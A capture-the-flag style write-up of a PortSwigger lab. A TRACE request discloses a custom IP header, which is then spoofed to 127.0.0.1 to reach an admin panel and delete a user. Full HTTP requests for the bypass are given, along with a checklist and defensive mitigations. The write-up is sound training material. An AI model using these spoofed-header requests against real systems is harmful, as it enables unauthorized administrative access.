## Lab Overview

**Lab:** Authentication bypass via information disclosure  
**Category:** Information Disclosure / Authentication Bypass  
**Difficulty:** Practitioner  
**Platform:** PortSwigger Web Security Academy

### Objective

The application contains an administration interface that is restricted to local users.

The goal is to:

1. Discover the custom HTTP header used by the application to determine the client's IP address.
    
2. Abuse this header to make the application believe that the request originates from localhost.
    
3. Access the `/admin` interface.
    
4. Delete the user `carlos`.
    

---

# 1. Initial Reconnaissance

After logging in with:

```text
wiener:peter
```

I attempted to access:

```http
GET /admin HTTP/2
```

The server returned:

```http
HTTP/2 401 Unauthorized
```

The response body contained:

```text
Admin interface only available to local users
```

This was an important clue.

It suggested that the application was not simply checking whether the user was an administrator. Instead, access was probably based on the **source IP address**.

---

# 2. Initial Attempts

I first looked for exposed source/configuration files.

Examples:

```text
/config.php
```

and other common paths.

No useful information was disclosed.

I also inspected the page source looking for JavaScript files that might contain the custom header.

The only relevant script found was:

```html
<script src="/resources/labheader/js/labHeader.js"></script>
```

This was PortSwigger's lab-header JavaScript and did not contain the application's custom authentication logic.

### Lesson

Do not assume that information disclosure must come from:

- `.php` files
    
- `.git`
    
- JavaScript
    
- source code
    
- backup files
    

Information can also be disclosed through **HTTP methods and server behavior**.

---

# 3. Discovering the Information Disclosure

Because `/admin` mentioned local users, I suspected that the application was using an IP-based access control mechanism.

I sent a `TRACE` request to `/admin`:

```http
TRACE /admin HTTP/2
Host: <LAB-HOST>
Cookie: session=<SESSION>
```

The response disclosed the following custom header:

```http
X-Custom-IP-Authorization: 156.201.208.238
```

This was the key piece of information required by the lab.

---

# 4. Understanding the Custom Header

The important discovery was:

```text
X-Custom-IP-Authorization
```

The application was trusting this custom header when determining the client's IP address.

The original value was:

```text
156.201.208.238
```

The application considered non-local users unauthorized.

This suggested that changing the value to a localhost address could bypass the restriction.

---

# 5. Authentication Bypass

I sent the following request:

```http
GET /admin HTTP/2
Host: <LAB-HOST>
Cookie: session=<SESSION>
X-Custom-IP-Authorization: 127.0.0.1
```

The server changed its response from:

```http
HTTP/2 401 Unauthorized
```

to:

```http
HTTP/2 200 OK
```

The administration interface was now accessible.

### Why did this work?

The application effectively trusted a client-controlled header when determining whether the request originated from localhost.

Conceptually, the vulnerable logic was similar to:

```text
if client_ip == 127.0.0.1:
    allow_admin()
else:
    deny()
```

Because the application trusted:

```http
X-Custom-IP-Authorization
```

the attacker could control the value used for the authorization decision.

---

# 6. Deleting Carlos

The admin interface revealed the deletion endpoint:

```http
GET /admin/delete?username=carlos
```

I sent the request with the same header:

```http
GET /admin/delete?username=carlos HTTP/2
Host: <LAB-HOST>
Cookie: session=<SESSION>
X-Custom-IP-Authorization: 127.0.0.1
```

The application accepted the request and deleted:

```text
carlos
```

The lab was successfully solved.

---

# 7. Complete Attack Chain

The complete attack chain was:

```text
Login as wiener
       │
       ▼
GET /admin
       │
       ▼
401 Unauthorized
       │
       ▼
"Admin interface only available to local users"
       │
       ▼
Suspect IP-based access control
       │
       ▼
TRACE /admin
       │
       ▼
Discover:
X-Custom-IP-Authorization
       │
       ▼
Set:
X-Custom-IP-Authorization: 127.0.0.1
       │
       ▼
GET /admin
       │
       ▼
200 OK
       │
       ▼
GET /admin/delete?username=carlos
       │
       ▼
Carlos deleted
       │
       ▼
LAB SOLVED
```

---

# 8. Why `TRACE` Was Important

The interesting part of this lab is not simply adding a header.

The real vulnerability chain is:

```text
Information Disclosure
        +
Trust in Client-Controlled Header
        +
Broken Access Control
        =
Authentication Bypass
```

`TRACE` helped reveal information about the HTTP request as processed by the application.

This disclosed the custom header:

```http
X-Custom-IP-Authorization
```

Without knowing the header name, discovering the correct bypass would be much harder.

---

# 9. Key Takeaways

## 9.1 HTTP methods can disclose information

When investigating a web application, don't limit testing to:

```text
GET
POST
```

Also consider methods such as:

```text
TRACE
OPTIONS
HEAD
```

Their responses may reveal:

- supported methods
    
- headers
    
- proxy behavior
    
- internal information
    
- request transformations
    
- debugging information
    

---

## 9.2 Custom security headers should not automatically be trusted

A header such as:

```http
X-Custom-IP-Authorization
```

is just an HTTP header.

The client can potentially send it.

Therefore, it should **not** be used as a trusted source of security-sensitive information unless the application can guarantee that it was added by a trusted intermediary.

---

## 9.3 Client IP spoofing can become an authorization vulnerability

If an application uses something like:

```http
X-Forwarded-For
X-Real-IP
X-Client-IP
```

or a custom equivalent for authorization, investigate whether the value can be controlled by the client.

A dangerous implementation could effectively become:

```text
Client
  │
  │ X-Custom-IP-Authorization: 127.0.0.1
  ▼
Application
  │
  │ "Request is from localhost"
  ▼
Admin Access
```

---

# 10. Methodology for Similar Bugs

When you encounter:

```text
401 Unauthorized
```

or:

```text
403 Forbidden
```

and the response gives a clue such as:

```text
Only available to local users
Internal users only
Restricted to localhost
Admin interface only available internally
```

think about **how the application determines the client's location**.

### Checklist

-  Inspect the complete response.
    
-  Look for IP-related messages.
    
-  Inspect request/response headers.
    
-  Try `TRACE`.
    
-  Try `OPTIONS`.
    
-  Look for custom `X-*` headers.
    
-  Check whether the application trusts client-controlled IP headers.
    
-  Test localhost values such as `127.0.0.1`.
    
-  Check whether access control changes.
    
-  Reuse the bypass on sensitive endpoints.
    

---

# 11. Vulnerability Classification

This lab combines multiple security weaknesses.

### Primary Category

**Information Disclosure**

The `TRACE` request disclosed the custom header used by the application.

### Secondary Category

**Broken Access Control / Authentication Bypass**

The application trusted a client-controlled header to determine whether the request originated from localhost.

### Security Impact

An attacker could potentially:

- access internal administration functionality
    
- bypass IP-based restrictions
    
- perform administrative actions
    
- delete users
    
- potentially access other internal-only functionality
    

---

# 12. Defensive Mitigation

Applications should not rely on arbitrary client-controlled headers for authentication or authorization.

Instead:

### 1. Do not trust arbitrary IP headers

Headers such as:

```http
X-Forwarded-For
X-Real-IP
X-Custom-IP-Authorization
```

should only be trusted when they are added/validated by a trusted reverse proxy.

### 2. Use proper authentication and authorization

Admin access should rely on strong authentication and server-side authorization rather than:

```text
"If IP == localhost → admin"
```

### 3. Disable unnecessary HTTP methods

If `TRACE` is not required, it should generally be disabled.

### 4. Validate proxy configuration

If the application is behind a proxy/load balancer, make sure the application knows exactly which proxy is trusted to provide client IP information.

---

# 13. Burp Suite Requests

### Discover the header

```http
TRACE /admin HTTP/2
Host: <LAB-HOST>
Cookie: session=<SESSION>
```

Disclosed:

```http
X-Custom-IP-Authorization: 156.201.208.238
```

### Authentication bypass

```http
GET /admin HTTP/2
Host: <LAB-HOST>
Cookie: session=<SESSION>
X-Custom-IP-Authorization: 127.0.0.1
```

Expected result:

```text
200 OK
```

### Delete Carlos

```http
GET /admin/delete?username=carlos HTTP/2
Host: <LAB-HOST>
Cookie: session=<SESSION>
X-Custom-IP-Authorization: 127.0.0.1
```

Result:

```text
User carlos deleted
```

---

# 14. Final Lesson

The important skill from this lab is **not memorizing `TRACE` + `X-Custom-IP-Authorization`**.

The important methodology is recognizing the chain:

```text
Application behavior
        ↓
Error / response clue
        ↓
Identify what security decision is being made
        ↓
Determine what input controls that decision
        ↓
Find information disclosure that reveals the input
        ↓
Test whether the input is client-controlled
        ↓
Exploit the broken trust boundary
```

In this lab:

```text
"local users only"
        ↓
IP-based access control
        ↓
TRACE
        ↓
X-Custom-IP-Authorization
        ↓
127.0.0.1
        ↓
Admin access
        ↓
Delete Carlos
```

**Core takeaway:**

> Never blindly trust client-controlled HTTP headers for authentication or authorization decisions.